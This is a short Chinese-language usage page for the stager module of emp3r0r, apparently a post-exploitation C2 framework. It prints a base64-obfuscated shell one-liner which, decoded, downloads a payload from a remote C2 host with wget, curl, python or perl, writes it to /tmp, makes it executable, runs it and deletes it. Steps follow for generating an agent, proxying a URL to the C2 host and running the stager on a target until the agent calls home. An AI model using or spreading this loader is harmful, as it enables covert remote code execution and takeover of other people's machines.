## 简介

引导程序可以是一个 shell 命令单行或一小段可以在目标主机上轻松执行的脚本代码。一旦运行，就会下载并启动一个（混淆过的）代理二进制文件。

对于 Linux 主机，常见的引导程序如下所示：

```bash
echo 'ZCgpIHsKd2dldCAtcSAiJDEiIC1PLXx8Y3VybCAtZmtzTCAiJDEifHxweXRob24gLWMgImltcG9ydCB1cmxsaWI7dT11cmxsaWIudXJsb3BlbignJHsxfScpO3ByaW50KHUucmVhZCgpKTsifHxweXRob24gLWMgImltcG9ydCB1cmxsaWIucmVxdWVzdDtpbXBvcnQgc3lzO3U9dXJsbGliLnJlcXVlc3QudXJsb3BlbignJDEnKTtzeXMuc3Rkb3V0LmJ1ZmZlci53cml0ZSh1LnJlYWQoKSk7Inx8cGVybCAtZSAidXNlIExXUDo6U2ltcGxlO1wkcmVzcD1nZXQoXCIkezF9XCIpO3ByaW50KFwkcmVzcCk7Igp9CmQgJ2h0dHA6Ly9lbXAzcjByLmptMzMtbmcuY29tOjI1MDQyJz4vdG1wL1p1JiZiYXNlNjQgLWQgPC90bXAvWnU+L3RtcC9adWtXU0VmSlVwR3NBbG5aeE9qQ0lmCmNobW9kICt4IC90bXAvWnVrV1NFZkpVcEdzQWxuWnhPakNJZgovdG1wL1p1a1dTRWZKVXBHc0Fsblp4T2pDSWYKcm0gLWYgL3RtcC9adSo=' | base64 -d | sh
```

## 使用方法

1. 在 `emp3r0r` 控制台中，输入 `gen_agent` 以构建所需的代理二进制文件。

2. 一旦生成代理，输入 `use stager` 以进入引导程序模块。您将被提示选择一个 `type`。目前，建议使用 `bash`。

3. 这里有一些重要说明：
   - 引导程序需要一个 URL 来下载混淆的代理二进制文件，该文件已在随机 HTTP 端口上提供服务。
   - 您可以创建一个 URL，例如 `http://some_domain.com/some_path`，该 URL 应该反向代理到 `http://c2_host:port`。当请求该 URL 时，将返回代理二进制文件。

4. 在目标主机上运行生成的 shell 命令或其他类型的引导程序，等待代理拨打回家。